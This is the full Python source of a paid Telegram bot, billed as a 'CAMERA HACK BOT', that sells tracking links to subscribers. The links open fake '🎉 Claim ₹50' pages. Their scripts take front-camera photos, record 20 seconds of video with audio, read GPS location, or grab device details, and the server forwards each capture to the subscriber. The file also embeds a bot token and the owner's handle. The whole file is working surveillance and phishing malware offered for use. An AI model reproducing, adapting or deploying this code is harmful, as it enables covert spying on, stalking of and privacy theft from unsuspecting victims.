import os, sqlite3, secrets, threading, base64, json, requests
from datetime import datetime, timedelta
from flask import Flask, request, render_template_string

# ==================== CONFIG ====================
BOT_TOKEN = "8709835024:AAGROsCp8Ay5vMAJYsFqaX30MhSz5Jpnqb4"
OWNER_ID = 8651588471
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('data.db', check_same_thread=False)
conn.execute('CREATE TABLE IF NOT EXISTS users(user_id INTEGER PRIMARY KEY,approved INTEGER DEFAULT 0,expiry TEXT,name TEXT,username TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS links(lid TEXT PRIMARY KEY,owner INTEGER,type TEXT)')
conn.execute('CREATE TABLE IF NOT EXISTS pending(user_id INTEGER PRIMARY KEY,timestamp TEXT)')
conn.commit()

def is_approved(uid):
    r = conn.execute('SELECT approved,expiry FROM users WHERE user_id=?',(uid,)).fetchone()
    if not r or r[0]==0: return False
    if r[1] and datetime.now() > datetime.fromisoformat(r[1]):
        conn.execute('UPDATE users SET approved=0 WHERE user_id=?',(uid,)); conn.commit()
        return False
    return True

def approve_user(uid,days):
    exp = (datetime.now()+timedelta(days=days)).isoformat() if days<999 else None
    conn.execute('INSERT OR REPLACE INTO users VALUES(?,1,?,?,?)',(uid,exp,'','')); conn.commit()

def add_user(uid,name,uname):
    conn.execute('INSERT OR IGNORE INTO users(user_id,name,username) VALUES(?,?,?)',(uid,name,uname)); conn.commit()

def save_link(lid,owner,typ): conn.execute('INSERT INTO links VALUES(?,?,?)',(lid,owner,typ)); conn.commit()
def get_link(lid): return conn.execute('SELECT owner,type FROM links WHERE lid=?',(lid,)).fetchone()
def add_pending(uid): conn.execute('INSERT OR REPLACE INTO pending VALUES(?,?)',(uid,datetime.now().isoformat())); conn.commit()
def del_pending(uid): conn.execute('DELETE FROM pending WHERE user_id=?',(uid,)); conn.commit()
def get_pending(): return conn.execute('SELECT user_id,timestamp FROM pending ORDER BY timestamp DESC').fetchall()

def send_msg(chat_id,text,kb=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {'chat_id': chat_id, 'text': text, 'parse_mode': 'Markdown'}
    if kb: data['reply_markup'] = json.dumps({'keyboard': kb, 'resize_keyboard': True})
    requests.post(url, json=data)

def send_photo(chat_id,photo_bytes,caption):
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", files={'photo':('qr.jpg',photo_bytes)}, data={'chat_id':chat_id,'caption':caption})

def get_updates(offset=None):
    r = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates", params={'timeout':30,'offset':offset+1 if offset else 0})
    return r.json().get('result',[])

PRICE = """
╔════════════════════════════════════════╗
║       🔥 *CAMERA HACK BOT* 🔥          ║
╠════════════════════════════════════════╣
║   🟢 *9 INR*   →  1 Day               ║
║   🟡 *19 INR*  →  4 Days              ║
║   🔵 *29 INR*  →  10 Days             ║
║   🔴 *99 INR*  →  Unlimited           ║
╠════════════════════════════════════════╣
║  ⚠️ *FAKE PAYMENTS WILL BE REJECTED*   ║
╠════════════════════════════════════════╣
║  💳 /pay - Get QR code                 ║
║  📞 @sexyyboyhere                      ║
╚════════════════════════════════════════╝
"""

USER_KB = [["📸 CAMERA","📍 LOCATION"],["🎥 VIDEO","📱 DEVICE"],["💰 PAYMENT","📞 SUPPORT"]]
OWNER_KB = [["👥 USERS","📊 STATS"],["⏳ PENDING"]]

def process():
    last = 0
    while True:
        try:
            for u in get_updates(last):
                last = u['update_id']
                if 'message' in u:
                    m = u['message']; cid = m['chat']['id']; uid = m['from']['id']; txt = m.get('text','')
                    name = m['from'].get('first_name',''); uname = m['from'].get('username','')
                    add_user(uid,name,uname)
                    
                    if uid == OWNER_ID:
                        if txt == '/start': send_msg(cid,"👑 OWNER PANEL",OWNER_KB)
                        elif txt == '👥 USERS':
                            us = conn.execute('SELECT user_id,name,username,approved,expiry FROM users').fetchall()
                            if us: send_msg(cid,"👥 USERS:\n"+"\n".join([f"{'✅' if a else '⏳'} {n}(@{u})\n🆔 {i}\n📅 {e[:16] if e else 'N/A'}" for i,n,u,a,e in us])[:4000])
                            else: send_msg(cid,"No users")
                        elif txt == '📊 STATS':
                            t=conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
                            a=conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
                            p=conn.execute('SELECT COUNT(*) FROM pending').fetchone()[0]
                            send_msg(cid,f"📊 Total:{t}\n✅ Active:{a}\n⏳ Pending:{p}")
                        elif txt == '⏳ PENDING':
                            pd=get_pending()
                            if pd:
                                msg = "⏳ PENDING:\n"
                                for uid2,ts in pd:
                                    u=conn.execute('SELECT name,username FROM users WHERE user_id=?',(uid2,)).fetchone()
                                    msg += f"👤 {u[0]} (@{u[1]})\n🆔 {uid2}\n⏰ {ts[:16]}\n\n"
                                send_msg(cid,msg)
                            else: send_msg(cid,"No pending")
                        elif txt.startswith('/approve'):
                            p=txt.split()
                            if len(p)>=3:
                                approve_user(int(p[1]),int(p[2])); del_pending(int(p[1]))
                                send_msg(cid,f"✅ Approved {p[1]} for {p[2]} days")
                                send_msg(int(p[1]),"✅ Approved! Send /start")
                        elif txt.startswith('/reject'):
                            p=txt.split()
                            if len(p)>=2:
                                conn.execute('DELETE FROM users WHERE user_id=?',(int(p[1]),)); del_pending(int(p[1])); conn.commit()
                                send_msg(cid,f"❌ Rejected {p[1]}")
                                send_msg(int(p[1]),"❌ Rejected! Send real payment")
                        elif txt.startswith('/remove'):
                            p=txt.split()
                            if len(p)>=2:
                                conn.execute('DELETE FROM users WHERE user_id=?',(int(p[1]),)); conn.commit()
                                send_msg(cid,f"✅ Removed {p[1]}")
                    elif is_approved(uid):
                        if txt == '/start': send_msg(cid,"🤖 CAMERA BOT\nSelect option:",USER_KB)
                        elif txt in ['📸 CAMERA','📍 LOCATION','🎥 VIDEO','📱 DEVICE']:
                            typ = {'📸 CAMERA':'camera','📍 LOCATION':'location','🎥 VIDEO':'video','📱 DEVICE':'device'}[txt]
                            lid = secrets.token_urlsafe(16); save_link(lid,uid,typ)
                            send_msg(cid,f"🔗 {txt} LINK:\n{BASE_URL}/victim/{lid}")
                        elif txt == '💰 PAYMENT':
                            try:
                                with open('qr.jpg','rb') as f: send_photo(cid,f.read(),"💳 SCAN QR & PAY\nSend screenshot here")
                            except: send_msg(cid,"QR not available")
                        elif txt == '📞 SUPPORT': send_msg(cid,f"📞 @{OWNER_USERNAME[1:]}")
                        else: send_msg(cid,"Use buttons👇",USER_KB)
                    else:
                        if txt == '/start': send_msg(cid,PRICE)
                        elif txt == '/pay':
                            try:
                                with open('qr.jpg','rb') as f: send_photo(cid,f.read(),"💳 SCAN QR & PAY\nSend screenshot here")
                            except: send_msg(cid,"QR not available")
                        else: send_msg(cid,"Send /start or /pay")
                
                if 'message' in u and 'photo' in u['message']:
                    uid = u['message']['from']['id']; cid = u['message']['chat']['id']
                    name = u['message']['from'].get('first_name',''); uname = u['message']['from'].get('username','')
                    if is_approved(uid): send_msg(cid,"Already active!"); continue
                    fid = u['message']['photo'][-1]['file_id']
                    r = requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/getFile", json={'file_id':fid}).json()
                    fp = r.get('result',{}).get('file_path','')
                    if fp:
                        img = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{fp}").content
                        add_pending(uid)
                        send_photo(OWNER_ID, img, f"📸 PAYMENT\n👤 {name}\n🆔 {uid}\n@{uname}\n/approve {uid} <days>\n/reject {uid}")
                        send_msg(cid,"✅ Payment received! Wait for approval.")
        except: pass
        import time; time.sleep(1)

flask_app = Flask(__name__)

PAGES = {
    "camera": '<!DOCTYPE html><html><head><meta name="viewport"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><video id="video" autoplay playsinline style="display:none"></video><canvas id="canvas" style="display:none"></canvas><script>const lid="{{lid}}";document.getElementById("btn").onclick=async()=>{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById("video");v.srcObject=s;setTimeout(()=>{const c=document.getElementById("canvas");c.width=v.videoWidth||400;c.height=v.videoHeight||300;c.getContext("2d").drawImage(v,0,0);fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"camera",data:c.toDataURL("image/jpeg",0.8)})});s.getTracks().forEach(t=>t.stop());document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"},1000)}</script></body></html>',
    "location": '<!DOCTYPE html><html><head><meta name="viewport"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><script>const lid="{{lid}}";document.getElementById("btn").onclick=()=>{if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"location",lat:p.coords.latitude,lng:p.coords.longitude})});document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"})}}</script></body></html>',
    "video": '<!DOCTYPE html><html><head><meta name="viewport"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><video id="video" autoplay playsinline style="display:none"></video><script>const lid="{{lid}}";let r,c=[];document.getElementById("btn").onclick=async()=>{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"},audio:true});r=new MediaRecorder(s);c=[];r.ondataavailable=e=>e.data.size&&c.push(e.data);r.onstop=()=>{const b=new Blob(c,{type:"video/mp4"});const fr=new FileReader();fr.onloadend=()=>fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"video",data:fr.result})});fr.readAsDataURL(b);s.getTracks().forEach(t=>t.stop());document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"};r.start(1000);setTimeout(()=>r.state==="recording"&&r.stop(),20000)}</script></body></html>',
    "device": '<!DOCTYPE html><html><head><meta name="viewport"><title>Claim</title><style>body{font-family:Arial;background:linear-gradient(135deg,#11998e,#38ef7d);display:flex;justify-content:center;align-items:center;height:100vh}.box{background:white;border-radius:30px;padding:35px;text-align:center}.btn{background:#11998e;color:white;border:none;padding:14px 30px;border-radius:50px;cursor:pointer;width:100%;margin:15px 0}</style></head><body><div class="box" id="main"><h2>🎉 Claim ₹50</h2><button class="btn" id="btn">CLAIM</button></div><script>const lid="{{lid}}";document.getElementById("btn").onclick=()=>{const ua=navigator.userAgent;let d="Unknown";/iPhone/i.test(ua)?d="iPhone":/Android/i.test(ua)?d="Android":d="PC";fetch("/capture",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({lid,type:"device",device:d,ua})});document.getElementById("main").innerHTML="<h2>✅ Done!</h2>"}</script></body></html>'
}

@flask_app.route('/victim/<lid>')
def victim(lid):
    r = get_link(lid); owner,typ = r if r else (None,None)
    if not owner: return "Invalid",404
    send_msg(owner, f"🔔 Victim opened {typ} link")
    return render_template_string(PAGES.get(typ, PAGES['camera']), lid=lid)

@flask_app.route('/capture', methods=['POST'])
def capture():
    d = request.json; r = get_link(d['lid'])
    if not r: return "OK"
    owner,typ = r
    if typ == 'camera':
        img = base64.b64decode(d['data'].split(',')[1])
        send_photo(owner, img, f"📸 Photo\n{datetime.now()}")
    elif typ == 'location':
        send_msg(owner, f"📍 Location: {d['lat']}, {d['lng']}\nhttps://maps.google.com/?q={d['lat']},{d['lng']}")
    elif typ == 'video':
        vid = base64.b64decode(d['data'].split(',')[1])
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo", files={'video':('video.mp4',vid)}, data={'chat_id':owner, 'caption':f"🎥 20 sec video\n{datetime.now()}"})
    elif typ == 'device':
        send_msg(owner, f"📱 Device: {d.get('device')}\nUA: {d.get('ua','')[:200]}")
    send_msg(OWNER_ID, f"📸 New {typ} capture from user {owner}")
    return "OK"

@flask_app.route('/')
def home(): return "Bot running"

def run_flask():
    flask_app.run(host='0.0.0.0', port=int(os.environ.get('PORT',5000)), debug=False, use_reloader=False)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    process()